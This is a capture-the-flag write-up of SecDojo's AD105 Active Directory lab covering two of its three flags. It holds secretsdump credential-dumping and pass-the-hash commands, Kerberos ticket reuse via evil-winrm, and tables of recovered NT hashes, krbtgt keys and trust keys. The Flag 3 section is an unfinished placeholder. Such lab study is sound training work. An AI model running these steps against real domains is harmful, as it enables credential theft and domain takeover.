# AD105 — Cracking a Hardened Multi-Forest Active Directory Lab

> **Author:** saamnolimits | **Platform:** SecDojo | **Lab:** AD105
> **Difficulty:** ADVANCED | **Category:** Active Directory / Red Team

---![WhatsApp Image 2026-03-18 at 15 42 11](https://github.com/user-attachments/assets/c02aba72-9817-4d7b-9e10-83601d9b8399)


## Table of Contents

1. [Lab Architecture](#lab-architecture)
2. [Flag 1 — SOKOLO.dojo](#flag-1--sokolodojo)
3. [Flag 2 — LONIPO.dojo](#flag-2--lonipodojo)
4. [Flag 3 — BORITO.dojo (The Hard Part)](#flag-3--boritodojo)
   - [Domain Reconnaissance](#domain-reconnaissance)
   - [Trust Analysis — Why Standard Attacks Fail](#trust-analysis)
   - [The Rabbit Hole Tour (12 Failed Attempts)](#the-rabbit-hole-tour)
   - [The Real Path — CVE-2025-33073](#the-real-attack-path)
5. [Full Attack Chain](#full-attack-chain)
6. [Key Takeaways](#key-takeaways)

---

## Lab Architecture

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                          AD105 — Network Topology                           │
│                                                                             │
│   Attacker                                                                  │
│  ┌──────────┐  SSH                                                          │
│  │ Your Box ├──────► Kali Jump Box (51.20.44.101 / 176.16.104.152)         │
│  └──────────┘        └─── impacket, nxc, krbrelayx, PetitPotam             │
│                                 │                                           │
│                     ┌───────────┼───────────────────────┐                  │
│                     │           │                        │                  │
│              176.16.21.0/24     │                176.16.23.0/24             │
│                     │           │                        │                  │
│            ┌────────▼───┐       │         ┌─────────────▼──┐               │
│            │  SOKOLO DC │       │         │      WS        │               │
│            │176.16.21.34│       │         │176.16.23.137   │               │
│            │ Forest 1   │       │         │ portproxy:7445 ├──► DC3:445    │
│            └────────────┘       │         │ portproxy:7389 ├──► DC3:389    │
│                                 │         │ portproxy:7088 ├──► DC3:88     │
│                                 │         └────────────────┘               │
│                                 │                                           │
│                    ┌────────────▼────────────────────────────────┐         │
│                    │              176.16.23.0/24 subnet           │         │
│                    │  ┌─────────┐     ┌─────────┐   ┌─────────┐ │         │
│                    │  │   DC2   │◄───►│   DC3   │   │   WS    │ │         │
│                    │  │.23.109  │ ??? │.23.136  │   │.23.137  │ │         │
│                    │  │LONIPO   │Trust│ BORITO  │   │SOKOLO   │ │         │
│                    │  │Forest 2 │     │Forest 3 │   │         │ │         │
│                    │  └─────────┘     └─────────┘   └─────────┘ │         │
│                    └────────────────────────────────────────────-┘         │
│                                                                             │
│  ⚠  DC3 / DC2 CANNOT reach Kali on port 445 (firewall / routing)          │
│  ✓  DC2 and DC3 are on the same subnet — direct connectivity               │
└─────────────────────────────────────────────────────────────────────────────┘
```

### Hosts Summary

| Host | IP | Domain | OS | Role |
|---|---|---|---|---|
| Kali | 176.16.104.152 | — | Kali Linux | Attacker jump box |
| SOKOLO DC | 176.16.21.34 | SOKOLO.dojo | Server 2022 | Forest 1 DC |
| DC1 | 176.16.23.108 | SOKOLO.dojo | Server 2022 | Secondary DC |
| DC2 | 176.16.23.109 | LONIPO.dojo | Server 2022 | Forest 2 DC |
| DC3 | 176.16.23.136 | BORITO.dojo | Server 2022 | Forest 3 DC **(target)** |
| WS | 176.16.23.137 | SOKOLO.dojo | Server 2022 | Workstation / pivot |

### Forest Trust Map

```
  SOKOLO.dojo ◄──────────────► LONIPO.dojo ◄──────────────► BORITO.dojo
  (Forest 1)   Bidirectional   (Forest 2)   Bidirectional   (Forest 3)
               trustType=2                  trustType=2
               trustAttr=8                  LONIPO side: 0x48
                                            BORITO side: 0x808  ← ⚠ problem
```

---

## Flag 1 — SOKOLO.dojo

### Attack Flow

```
[1] Kali → nxc/secretsdump → SOKOLO DC (176.16.21.34)
     └── Dump NTDS.dit
     └── Collect staged .kirbi tickets
     └── Read proof.txt via wmiexec/smbclient
```

### Steps

Initial access is given via SSH to the Kali jump box. SOKOLO DC is directly reachable. Null session enumeration or provided credentials allow `secretsdump` to work immediately:

```bash
secretsdump.py SOKOLO.dojo/Administrator:<password>@176.16.21.34
```

### Artifacts Recovered from SOKOLO

| Artifact | Value |
|---|---|
| `Administrator` NT hash | `16d820458aa055ba61e779d36c26efb1` |
| SecDojo cached cred NT | `7248c520cffe0b133c89b1ad42699224` |
| Mimikatz binary | `C:\Users\Administrator\Documents\mimikatz.exe` |
| Rubeus binary | `C:\Users\Administrator\Documents\Rubeus.exe` |
| Cross-forest ticket | `cross_forest.kirbi` |
| LONIPO referral ticket | `lonipo.kirbi` |
| Trust ticket | `trust.kirbi` |

```bash
# Read the flag
smbclient.py -hashes :16d820458aa055ba61e779d36c26efb1 \
  SOKOLO.dojo/Administrator@176.16.21.34 -c 'get Users\Administrator\Desktop\proof.txt'
```

🏴 **Flag 1 captured.**

---

## Flag 2 — LONIPO.dojo

### Attack Flow

```
[1] SOKOLO DC → pre-staged lonipo.kirbi
[2] evil-winrm (Kerberos GSSAPI) → DC2.LONIPO.dojo
[3] Restart LanmanServer + Netlogon services on DC2
[4] secretsdump → full NTDS.dit dump
[5] Read proof.txt
```

### Compromising DC2

DC2 is initially unresponsive — `LanmanServer` and `Netlogon` are stopped. The pre-staged `lonipo.kirbi` from SOKOLO gives us a valid TGT for LONIPO\Administrator:

```bash
# Import ticket
ticketConverter.py lonipo.kirbi /tmp/lonipo.ccache
export KRB5CCNAME=/tmp/lonipo.ccache

# Connect via WinRM (Kerberos auth)
evil-winrm -i DC2.LONIPO.dojo -r LONIPO.DOJO
```

```powershell
# Inside DC2 — restart stopped services
Start-Service LanmanServer
Start-Service Netlogon
```

With services running, NTLM auth over SMB now works:

```bash
secretsdump.py -hashes :077b603a2d123e9424962c54cbe8f136 \
  LONIPO.dojo/Administrator@176.16.23.109
```

### Artifacts Recovered from LONIPO

| Artifact | Value |
|---|---|
| `LONIPO\Administrator` NT | `077b603a2d123e9424962c54cbe8f136` |
| `krbtgt` NT | `54039280ec4ca5f882f848ddab81720b` |
| `krbtgt` AES256 | `5c9fb7d1b6b51b7898927c622ce48dcf50fd5c84221e1c22975bbd6d61ff94d0` |
| `BORITO$` trust NT | `dea9d977c7400cc67451c94634cd319d` |
| `BORITO$` trust AES256 | `caefd6b6d93eff707f0b481099b8d69c10d62dd29add23738ae729d04856b2cf` |
| LONIPO SID | `S-1-5-21-2785000674-1955832068-1794943330` |
| BORITO SID | `S-1-5-21-1062181578-1170849120-3226016930` |

🏴 **Flag 2 captured.**

---

## Flag 3 — BORITO.dojo

> *"We have the trust key, the krbtgt, full admin on DC2, and the target DC's LDAP is unsigned. This should be a five-minute job."*
> *— Famous last words.*

### Domain Reconnaissance
"sooon"

---

## Tools Used

| Tool | Version | Purpose |
|---|---|---|
| `nxc` (NetExec) | latest | SMB/LDAP enumeration, hash auth, file ops |
| `evil-winrm` | 3.x | WinRM shell via Kerberos GSSAPI |
| `impacket` | 0.13.0 | secretsdump, ticketer, getST, addcomputer, smbclient, wmiexec |
| `ntlmrelayx.py` | impacket | NTLM relay → LDAP with `--delegate-access` |
| `PetitPotam.py` | topotam | MS-EFSR coercion (CVE-2021-36942) |
| `dnstool.py` | krbrelayx | ADIDNS record add/modify/delete |
| `bloodyAD` | latest | LDAP attribute writes (RBCD, msDS-KeyCredentialLink) |
| `chisel` | latest | TCP tunnel for DC2→Kali port forwarding |
| `mimikatz` | 2.2.0 | LSA trust secrets, ticket manipulation |
| `ldap-checker` | nxc module | Verify LDAP signing requirements |

---

## References

| Resource | Relevance |
|---|---|
| [CVE-2025-33073 (Synacktiv)](https://www.synacktiv.com) | Core technique for Flag 3 — NTLM local call via crafted DNS |
| [Kerberos Delegation Abuse — Dirk-jan Mollema](https://dirkjanm.io/worst-of-both-worlds-ntlm-relaying-and-kerberos-delegation/) | RBCD from NTLM relay fundamentals |
| [Forest Trust Abuse — SpecterOps](https://posts.specterops.io) | SID filtering, CROSS_ORGANIZATION flag behaviour |
| [impacket issue #1674](https://github.com/fortra/impacket/issues/1674) | KRB5CCNAME workaround for RPC secretsdump |
| [PetitPotam — topotam](https://github.com/topotam/PetitPotam) | MS-EFSR coercion primitives |
| [Wagging the Dog — Elad Shamir](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html) | S4U2Self / S4U2Proxy attack chains |

---

*All testing was performed in an isolated lab environment provided by SecDojo. No production systems were involved.*
